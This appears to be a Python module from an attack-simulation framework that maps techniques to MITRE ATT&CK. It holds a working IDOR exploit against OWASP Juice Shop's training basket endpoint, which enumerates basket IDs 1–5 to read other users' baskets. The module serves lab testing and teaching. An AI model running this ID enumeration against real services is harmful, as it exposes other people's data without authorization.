"""
techniques/t1213_idor_basket.py

ATT&CK: T1213 - Data from Information Repositories
Tactic: Collection

Note on mapping: ATT&CK Enterprise doesn't have a dedicated IDOR
technique — it's a web-layer access-control flaw rather than an
enterprise intrusion primitive. T1213 (unauthorized collection from
a repository the attacker wasn't meant to access) is the closest
fit and is the mapping used by web-focused ATT&CK adaptations.
Document this reasoning in your README; reviewers may probe it.

Juice Shop's basket endpoint (/rest/basket/{id}) is a documented
training challenge ("View Basket") — the API never checks that the
basket id in the URL matches the authenticated user's basket. After
auth (from a prior step), this module probes nearby integer basket
IDs to access other users' basket contents.
"""

from core.attack_base import AttackTechnique, AttemptResult

PROBE_RANGE = range(1, 6)


class IDORBasketAccess(AttackTechnique):
    technique_id = "T1213"
    technique_name = "Data from Information Repositories (IDOR)"
    tactic = "Collection"

    def run(self, session, target_url, context):
        start = session.timer()
        own_basket_id = context.get("own_basket_id")
        attempts = 0

        for basket_id in PROBE_RANGE:
            if basket_id == own_basket_id:
                continue
            attempts += 1
            endpoint = f"/rest/basket/{basket_id}"
            resp = session.get(endpoint)

            if resp.status_code == 200:
                body = resp.json().get("data", {})
                if body and body.get("id") == basket_id:
                    return AttemptResult(
                        success=True,
                        attempts_count=attempts,
                        time_taken_ms=session.elapsed_ms(start),
                        response_signal=(
                            f"HTTP 200 returned basket {basket_id} contents "
                            "without server-side ownership check"
                        ),
                        payload_summary="Sequential integer ID enumeration — no authorization check on basket ownership",
                        target_endpoint="/rest/basket/{id}",
                    )

        return AttemptResult(
            success=False,
            attempts_count=attempts,
            time_taken_ms=session.elapsed_ms(start),
            response_signal="No out-of-scope basket returned in probed ID range",
            payload_summary="Probed integer basket IDs 1–5 for ownership enforcement",
            target_endpoint="/rest/basket/{id}",
        )
